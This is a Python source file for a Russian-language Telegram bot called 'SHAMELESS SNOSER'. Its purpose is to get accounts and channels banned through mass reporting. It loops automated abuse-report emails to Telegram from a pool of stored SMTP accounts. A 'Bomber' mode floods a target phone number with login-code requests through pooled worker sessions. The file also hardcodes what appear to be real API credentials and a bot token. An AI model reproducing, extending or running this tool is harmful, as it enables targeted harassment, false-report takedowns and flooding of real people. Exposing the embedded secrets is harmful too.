
import os
import asyncio
import random
import json
import smtplib
import glob
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

from telethon import TelegramClient
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, filters, 
    ContextTypes, ConversationHandler, CallbackQueryHandler
)

# --- [ КОНФИГУРАЦИЯ - ОБЯЗАТЕЛЬНО ЗАПОЛНИТЬ ] ---
API_ID = 20285721
API_HASH = '70975b55895c2f7a3f88dceb11a80574'
BOT_TOKEN = '8545803045:AAF3XPvh_meVss8LGts7Wf_s97dVrgAs0jY'
ADMIN_ID = 8278036814  # <--- ВПИШИТЕ ВАШ ТЕЛЕГРАМ ID

REQUIRED_CHANNEL_ID = -1003756167786  # ЗАМЕНИТЕ НА ВАШ ID
REQUIRED_CHANNEL_LINK = "https://t.me/+pt_IO6LsEq1mMzU6"
ACCESS_PASSWORD = "shameless"

# Состояния диалогов
PWD, MENU, INPUT_TARGET, DELAY = range(4)
A_MAIL, A_BROADCAST, A_SESS_PHONE, A_SESS_CODE = range(4, 8)

# --- РАБОТА С БАЗОЙ ---
DB_FILE = "database.json"

def load_db():
    if os.path.exists(DB_FILE):
        return json.load(open(DB_FILE, "r"))
    return {"users": [], "smtp": []}

def save_db(data):
    json.dump(data, open(DB_FILE, "w"), indent=4)

DB = load_db()

class UserState:
    def __init__(self):
        self.auth = False
        self.attacking = False
        self.stats = {"total": 0, "success": 0}
        self.target = ""
        self.type = ""

USERS = {}

def get_u(uid):
    if uid not in USERS: USERS[uid] = UserState()
    if uid not in DB["users"]:
        DB["users"].append(uid)
        save_db(DB)
    return USERS[uid]

# --- КЛАВИАТУРЫ ---

def main_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👤 Снос Аккаунта", callback_data="sn_acc"), 
         InlineKeyboardButton("📺 Снос Канала", callback_data="sn_chan")],
        [InlineKeyboardButton("💣 Bomber (+)", callback_data="sn_bomb")],
        [InlineKeyboardButton("📊 Моя Статистика", callback_data="sn_stats")]
    ])

def admin_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📧 Добавить почту", callback_data="adm_mail"),
         InlineKeyboardButton("📱 Добавить сессию", callback_data="adm_sess")],
        [InlineKeyboardButton("📢 Рассылка всем", callback_data="adm_bc")],
        [InlineKeyboardButton("⬅️ Меню юзера", callback_data="go_main")]
    ])

# --- АДМИН ПАНЕЛЬ ---

async def admin_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    sessions_count = len(glob.glob("worker_*.session"))
    text = (f"💎 <b>АДМИН-ПАНЕЛЬ</b>\n\n"
            f"👤 Юзеров в боте: {len(DB['users'])}\n"
            f"📧 Почт загружено: {len(DB['smtp'])}\n"
            f"📱 Рабочих сессий: {sessions_count}")
    
    if update.callback_query:
        await update.callback_query.message.edit_text(text, reply_markup=admin_kb(), parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=admin_kb(), parse_mode="HTML")
    return MENU

async def admin_actions(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "adm_bc":
        await query.message.reply_text("📝 Введите текст для рассылки всем пользователям:")
        return A_BROADCAST
    elif query.data == "adm_mail":
        await query.message.reply_text("📧 Пришлите почту в формате <code>email:password:smtp.server</code>", parse_mode="HTML")
        return A_MAIL
    elif query.data == "adm_sess":
        await query.message.reply_text("📱 Введите номер телефона (с +) для создания сессии:")
        return A_SESS_PHONE
    elif query.data == "go_main":
        return await show_main(update, context)

# Обработка функций админа
async def h_admin_bc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text
    for uid in DB["users"]:
        try: await context.bot.send_message(uid, f"📢 <b>СООБЩЕНИЕ ОТ АДМИНИСТРАЦИИ:</b>\n\n{text}", parse_mode="HTML")
        except: pass
    await update.message.reply_text("✅ Рассылка завершена!")
    return await admin_start(update, context)

async def h_admin_mail(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        data = update.message.text.split(":")
        DB["smtp"].append({"email": data[0], "pwd": data[1], "server": data[2]})
        save_db(DB)
        await update.message.reply_text("✅ Почта добавлена!")
    except: await update.message.reply_text("❌ Ошибка формата!")
    return await admin_start(update, context)

async def h_admin_sess_phone(update: Update, context: ContextTypes.DEFAULT_TYPE):
    phone = update.message.text.strip()
    client = TelegramClient(f"worker_{phone}", API_ID, API_HASH)
    await client.connect()
    try:
        req = await client.send_code_request(phone)
        context.user_data['client'] = client
        context.user_data['phone'] = phone
        context.user_data['hash'] = req.phone_code_hash
        await update.message.reply_text(f"🔢 Введите код из ТГ для {phone}:")
        return A_SESS_CODE
    except Exception as e:
        await update.message.reply_text(f"❌ Ошибка: {e}")
        return MENU

async def h_admin_sess_code(update: Update, context: ContextTypes.DEFAULT_TYPE):
    code = update.message.text.strip()
    client = context.user_data['client']
    phone = context.user_data['phone']
    try:
        await client.sign_in(phone, code, phone_code_hash=context.user_data['hash'])
        await update.message.reply_text(f"✅ Аккаунт {phone} успешно добавлен как воркер!")
        await client.disconnect()
    except Exception as e: await update.message.reply_text(f"❌ Ошибка: {e}")
    return await admin_start(update, context)

# --- ЛОГИКА ЮЗЕРА ---

async def get_my_id(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(f"Ваш ID: <code>{update.effective_user.id}</code>", parse_mode="HTML")

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    u = get_u(uid)
    if not u.auth:
        await update.message.reply_text("🔐 <b>Введите пароль доступа:</b>", parse_mode="HTML")
        return PWD
    return await check_sub(update, context)

async def h_pwd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.message.text == ACCESS_PASSWORD:
        get_u(update.effective_user.id).auth = True
        return await check_sub(update, context)
    await update.message.reply_text("❌ Неверный пароль!")
    return PWD

async def check_sub(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    try:
        m = await context.bot.get_chat_member(REQUIRED_CHANNEL_ID, uid)
        if m.status not in ['member', 'administrator', 'creator']: raise Exception()
    except:
        kb = [[InlineKeyboardButton("📢 Подписаться", url=REQUIRED_CHANNEL_LINK)], [InlineKeyboardButton("🔄 Проверить", callback_data="recheck")]]
        await update.message.reply_text("⚠️ Подпишитесь на канал для доступа!", reply_markup=InlineKeyboardMarkup(kb))
        return
    return await show_main(update, context)

async def show_main(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    cap = "<b>🔥 SHAMELESS SNOSER 🔥</b>\n\nДобро пожаловать в элитный софт."
    if os.path.exists("menu.png"):
        await context.bot.send_photo(uid, photo=open("menu.png", "rb"), caption=cap, reply_markup=main_kb(), parse_mode="HTML")
    else:
        await update.message.reply_text(cap, reply_markup=main_kb(), parse_mode="HTML")
    return MENU

# --- АТАКА ---

async def user_actions(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    u = get_u(query.from_user.id)
    
    if query.data == "sn_stats":
        await query.message.reply_text(f"📊 Статистика:\nЗапущено: {u.stats['total']}\nУспешно: {u.stats['success']}")
        return MENU
    elif query.data == "stop_snos":
        u.attacking = False
        await query.message.reply_text("🛑 Атака остановлена.")
        return await show_main(update, context)

    u.type = query.data
    await query.message.reply_text("🎯 Введите цель (ID/Username/Номер):")
    return INPUT_TARGET

async def h_target(update: Update, context: ContextTypes.DEFAULT_TYPE):
    get_u(update.effective_user.id).target = update.message.text
    await update.message.reply_text("⏱ Введите задержку (сек):")
    return DELAY

async def h_delay(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    u = get_u(uid)
    try: u.delay = int(update.message.text)
    except: u.delay = 5
    
    u.attacking = True
    asyncio.create_task(attack_loop(uid, context))
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("🛑 ОСТАНОВИТЬ", callback_data="stop_snos")]])
    await update.message.reply_text("🚀 Атака запущена!", reply_markup=kb)
    return MENU

async def attack_loop(uid, context):
    u = get_u(uid)
    while u.attacking:
        u.stats['total'] += 1
        success = False
        
        if u.type == "sn_bomb":
            workers = glob.glob("worker_*.session")
            s_name = random.choice(workers).replace(".session","") if workers else f"temp_{uid}"
            client = TelegramClient(s_name, API_ID, API_HASH)
            try:
                await client.connect()
                await client.send_code_request(u.target)
                success = True
            except: pass
            finally:
                await client.disconnect()
                if "temp_" in s_name: 
                    for f in glob.glob(f"{s_name}*"): os.remove(f)
        else:
            if DB["smtp"]:
                acc = random.choice(DB["smtp"])
                try:
                    msg = MIMEMultipart(); msg['From'] = acc['email']; msg['To'] = "abuse@telegram.org"; msg['Subject'] = "Report"
                    msg.attach(MIMEText(f"Reporting {u.target} for violations.", 'plain'))
                    s = smtplib.SMTP(acc['server'], 587); s.starttls(); s.login(acc['email'], acc['pwd'])
                    s.sendmail(acc['email'], "abuse@telegram.org", msg.as_string()); s.quit(); success = True
                except: pass

        if success: u.stats['success'] += 1
        if u.stats['total'] % 2 == 0:
            await context.bot.send_message(uid, f"📊 <b>Отчет:</b> {u.target}\nУспешно: {u.stats['success']}", parse_mode="HTML")
        await asyncio.sleep(u.delay)

# --- ЗАПУСК ---

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    
    conv = ConversationHandler(
        entry_points=[CommandHandler("start", start), CommandHandler("admin", admin_start)],
        states={
            PWD: [MessageHandler(filters.TEXT & ~filters.COMMAND, h_pwd)],
            MENU: [
                CallbackQueryHandler(admin_actions, pattern="^adm_"),
                CallbackQueryHandler(user_actions, pattern="^sn_"),
                CallbackQueryHandler(show_main, pattern="go_main"),
                CallbackQueryHandler(check_sub, pattern="recheck")
            ],
            INPUT_TARGET: [MessageHandler(filters.TEXT & ~filters.COMMAND, h_target)],
            DELAY: [MessageHandler(filters.TEXT & ~filters.COMMAND, h_delay)],
            A_MAIL: [MessageHandler(filters.TEXT & ~filters.COMMAND, h_admin_mail)],
            A_BROADCAST: [MessageHandler(filters.TEXT & ~filters.COMMAND, h_admin_bc)],
            A_SESS_PHONE: [MessageHandler(filters.TEXT & ~filters.COMMAND, h_admin_sess_phone)],
            A_SESS_CODE: [MessageHandler(filters.TEXT & ~filters.COMMAND, h_admin_sess_code)],
        },
        fallbacks=[CommandHandler("start", start), CommandHandler("admin", admin_start)]
    )
    
    app.add_handler(CommandHandler("id", get_my_id))
    app.add_handler(conv)
    app.run_polling()

if __name__ == "__main__":
    main()
